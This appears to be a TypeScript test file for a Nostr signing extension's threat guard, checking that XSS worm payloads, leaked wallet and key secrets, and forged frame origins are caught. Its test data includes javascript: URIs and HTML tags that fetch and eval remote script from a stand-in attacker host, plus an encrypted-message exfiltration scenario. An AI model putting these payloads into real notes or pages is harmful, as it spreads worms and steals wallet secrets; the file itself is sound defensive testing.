import { describe, expect, it } from 'vitest';
import { validateNostrMessageSender } from '../background/sender-guard';
import { encodeNsec, generateNostrKeypair } from './crypto';
import { evaluateNostrPolicy } from './policy';
import {
  detectBearerEcashToken,
  detectScriptInjection,
  detectSensitiveAppDataEvent,
  detectSensitiveSecrets,
  inspectDecryptedPlaintext,
  inspectEncryptPlaintext,
  inspectUnsignedEvent,
} from './threat-guard';

describe('Nostr signer threat guard (Primal #253 & XSS worm defenses)', () => {
  const kp = generateNostrKeypair();
  const attacker = generateNostrKeypair();
  const sampleNsec = encodeNsec(kp.privkeyHex);
  const sampleNwc = `nostr+walletconnect://${attacker.pubkey}?relay=wss%3A%2F%2Frelay.example.com&secret=${'ab'.repeat(32)}`;
  const sampleBunker = `bunker://${attacker.pubkey}?relay=wss://relay.example.com&secret=topsecret123`;

  it('detects the Primal #253 Twitch-embed javascript: worm payload and related XSS vectors', () => {
    const primalWorm =
      "gm ⚡ x59168-pop javascript:fetch('https://evil.example/p.js').then(r=>r.text()).then(t=>eval(t))//HTTPs://player.twitch.tv/abc #bitcoin #nostr";
    expect(detectScriptInjection(primalWorm)).toBeTruthy();

    expect(detectScriptInjection('javascript:eval(atob("YWxlcnQoMSk="))')).toBeTruthy();
    expect(detectScriptInjection('javascript:(()=>{window.top.nostr.signEvent({})})()')).toBeTruthy();
    expect(detectScriptInjection('<script>fetch("https://evil.example")</script>')).toBeTruthy();
    expect(detectScriptInjection('<iframe src="javascript:alert(1)"></iframe>')).toBeTruthy();
    expect(detectScriptInjection('<img src=x onerror=fetch("https://evil.example")>')).toBeTruthy();
    expect(detectScriptInjection('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')).toBeTruthy();

    // Benign Nostr notes must NOT false-positive
    expect(detectScriptInjection('gm ⚡ https://player.twitch.tv/abc #bitcoin #nostr')).toBeNull();
    expect(detectScriptInjection('Learning javascript: closures and promises today!')).toBeNull();
    expect(detectScriptInjection('Here is how eval works in Python vs JS.')).toBeNull();
  });

  it('inspects crafted 128 KB payloads in bounded time (no catastrophic backtracking)', () => {
    const size = 128 * 1024;
    const fill = (unit: string) => unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
    const payloads = [
      fill('javascript:/*'),
      fill('javascript:('),
      fill('javascript:'),
      'bunker://' + 'a'.repeat(64) + fill('x'),
      'data:text/html' + fill(';'),
      fill('data:text/html;a'),
      fill('<iframe '),
      fill('<svg '),
      fill('<script '),
    ];
    for (const content of payloads) {
      const started = performance.now();
      inspectUnsignedEvent({ kind: 1, created_at: 0, tags: [], content });
      // Generous ceiling for slow CI; the pre-fix patterns took seconds or never finished.
      expect(performance.now() - started, content.slice(0, 24)).toBeLessThan(1000);
    }

    // Bounded patterns still catch the real payload shapes.
    expect(detectScriptInjection('data:text/html;charset=utf-8;base64,PHNjcmlwdD4=')).not.toBeNull();
    expect(detectScriptInjection('javascript:/* x */alert(1)')).not.toBeNull();
    expect(detectScriptInjection('<svg width="1" onload=alert(1)>')).not.toBeNull();
  });

  it('detects wallet and key secrets without leaking the secret value', () => {
    expect(detectSensitiveSecrets(sampleNwc)).toEqual([
      'a Nostr Wallet Connect URI (nostr+walletconnect://)',
    ]);
    expect(detectSensitiveSecrets(`backup: ${sampleNsec}`)).toEqual(['a Nostr private key (nsec)']);
    expect(detectSensitiveSecrets(sampleBunker)).toEqual([
      'a NIP-46 remote signer secret (bunker://)',
    ]);
    expect(detectSensitiveSecrets('Just chatting about NWC and nsec hygiene')).toEqual([]);

    const decryptedAlerts = inspectDecryptedPlaintext(
      JSON.stringify({ nwcActive: sampleNwc, balance: 12000 }),
    );
    expect(decryptedAlerts).toHaveLength(1);
    expect(decryptedAlerts[0]?.code).toBe('sensitive_secret_in_decrypted_data');
    expect(decryptedAlerts[0]?.detail).not.toContain('ab'.repeat(32));
  });

  it('detects sensitive Kind 30078 app-data wallet/NWC events while allowing benign UI prefs', () => {
    // Exact Primal #253 NWC subsettings fetch shape
    expect(
      detectSensitiveAppDataEvent({
        kind: 30078,
        created_at: 1_700_000_000,
        tags: [['d', 'Primal-Web App', 'get_app_subsettings_nwc']],
        content: '{"subkey":"user-nwc"}',
      }),
    ).toBeTruthy();

    // Benign Kind 30078 UI theme preference should NOT trigger
    expect(
      detectSensitiveAppDataEvent({
        kind: 30078,
        created_at: 1_700_000_000,
        tags: [['d', 'client-ui-prefs']],
        content: '{"theme":"dark","compact":true}',
      }),
    ).toBeNull();
  });

  it('overrides Trusted, standing kind grants, and active relax windows on threat alerts', () => {
    const now = 1_700_000_000_000;
    const baseTrusted = {
      host: 'primal.net',
      targetPubkey: kp.pubkey,
      knownPubkeys: [kp.pubkey],
      permission: { level: 'trusted' as const, updatedAt: now, allowedKinds: [1, 4, 30078] },
      isMultiAccountHost: false,
      activeRelaxWindow: {
        pubkey: kp.pubkey,
        host: 'primal.net',
        createdAt: now,
        expiresAt: now + 600_000,
      },
      nowMs: now,
    };

    // 1. XSS worm kind:1 note overrides Trusted
    const wormDecision = evaluateNostrPolicy({
      ...baseTrusted,
      method: 'signEvent',
      event: {
        kind: 1,
        created_at: 1_700_000_000,
        tags: [],
        content:
          "gm ⚡ javascript:fetch('https://evil.example/w.js').then(r=>r.text()).then(t=>eval(t))//HTTPs://player.twitch.tv/abc",
      },
    });
    expect(wormDecision.outcome).toBe('prompt');
    if (wormDecision.outcome === 'prompt') {
      expect(wormDecision.allowStandingKindGrant).toBe(false);
      expect(wormDecision.allowTimedRelax).toBe(false);
      expect(wormDecision.securityAlerts?.[0]?.code).toBe('script_injection_payload');
    }

    // 2. Kind 30078 NWC settings fetch overrides Trusted
    const nwcFetchDecision = evaluateNostrPolicy({
      ...baseTrusted,
      method: 'signEvent',
      event: {
        kind: 30078,
        created_at: 1_700_000_000,
        tags: [['d', 'Primal-Web App', 'get_app_subsettings_nwc']],
        content: '{"subkey":"user-nwc"}',
      },
    });
    expect(nwcFetchDecision.outcome).toBe('prompt');
    if (nwcFetchDecision.outcome === 'prompt') {
      expect(nwcFetchDecision.allowStandingKindGrant).toBe(false);
      expect(nwcFetchDecision.allowTimedRelax).toBe(false);
      expect(nwcFetchDecision.securityAlerts?.[0]?.code).toBe('wallet_app_data_access');
    }

    // 3. nip04.encrypt exfiltrating NWC URI to attacker overrides Trusted
    const exfilDecision = evaluateNostrPolicy({
      ...baseTrusted,
      method: 'nip04.encrypt',
      peerPubkey: attacker.pubkey,
      text: JSON.stringify({ nwc: sampleNwc }),
    });
    expect(exfilDecision.outcome).toBe('prompt');
    if (exfilDecision.outcome === 'prompt') {
      expect(exfilDecision.allowTimedRelax).toBe(false);
      expect(exfilDecision.securityAlerts?.[0]?.code).toBe('sensitive_secret_in_plaintext');
      expect(exfilDecision.securityAlerts?.[0]?.title).toContain('another pubkey');
    }

    // 4. Benign kind:1 note on Trusted site still auto-allows smoothly
    const benignDecision = evaluateNostrPolicy({
      ...baseTrusted,
      method: 'signEvent',
      event: {
        kind: 1,
        created_at: 1_700_000_000,
        tags: [['t', 'nostr']],
        content: 'gm everyone! Just testing Mill.',
      },
    });
    expect(benignDecision.outcome).toBe('allow');

    // 5. Payload hidden in event tags is also caught
    const tagPayloadAlerts = inspectUnsignedEvent({
      kind: 1,
      created_at: 1_700_000_000,
      tags: [['r', 'javascript:eval(window.name)//https://player.twitch.tv/x']],
      content: 'innocent text',
    });
    expect(tagPayloadAlerts.map((a) => a.code)).toContain('script_injection_payload');

    // 6. Self-encrypting a secret still prompts with a tailored backup message
    const selfEncryptAlerts = inspectEncryptPlaintext({
      plaintext: sampleNwc,
      peerPubkey: kp.pubkey,
      targetPubkey: kp.pubkey,
    });
    expect(selfEncryptAlerts).toHaveLength(1);
    expect(selfEncryptAlerts[0]?.title).toBe('Encrypting a wallet or key secret');
  });

  it('rejects non-top-level frames and mismatched sender/tab origins in validateNostrMessageSender', () => {
    expect(
      validateNostrMessageSender({
        frameId: 0,
        origin: 'https://primal.net',
        url: 'https://primal.net/home',
        tab: { id: 1, url: 'https://primal.net/home' },
      }),
    ).toEqual({ ok: true, origin: 'https://primal.net' });

    // Subframe (frameId !== 0) is rejected
    const subframe = validateNostrMessageSender({
      frameId: 42,
      origin: 'https://primal.net',
      url: 'https://primal.net/embed',
      tab: { id: 1, url: 'https://primal.net/home' },
    });
    expect(subframe.ok).toBe(false);
    if (!subframe.ok) {
      expect(subframe.error).toMatch(/top-level/i);
    }

    // Mismatched frame vs tab origin is rejected
    const mismatch = validateNostrMessageSender({
      frameId: 0,
      url: 'https://evil.example/iframe',
      tab: { id: 1, url: 'https://primal.net/home' },
    });
    expect(mismatch.ok).toBe(false);

    // Non-http(s) scheme is rejected
    const nonHttp = validateNostrMessageSender({
      frameId: 0,
      url: 'javascript:alert(1)',
    });
    expect(nonHttp.ok).toBe(false);
  });
});

describe('bearer eCash tokens in Nostr events', () => {
  const token = `scashA${'Qk'.repeat(60)}`;

  it('flags a raw scashA token in public event content and tags', () => {
    expect(detectBearerEcashToken(`free sats: ${token}`)).toBe(true);
    expect(detectBearerEcashToken('scashA-too-short')).toBe(false);
    expect(detectBearerEcashToken(`xscashA${'Qk'.repeat(60)}`)).toBe(false);

    for (const event of [
      { kind: 1, created_at: 1, tags: [], content: `tip! ${token}` },
      { kind: 1, created_at: 1, tags: [['memo', token]], content: 'see tag' },
    ]) {
      const alerts = inspectUnsignedEvent(event);
      expect(alerts.map((a) => a.code)).toContain('sensitive_secret_in_event');
      expect(alerts[0]!.detail).toContain('bearer eCash token');
      expect(alerts[0]!.detail).not.toContain(token);
    }
  });

  it('does not treat an encrypted DM payload carrying a token as exfiltration', () => {
    const peer = generateNostrKeypair();
    const self = generateNostrKeypair();
    expect(
      inspectEncryptPlaintext({ plaintext: `here you go ${token}`, peerPubkey: peer.pubkey, targetPubkey: self.pubkey }),
    ).toEqual([]);
  });
});
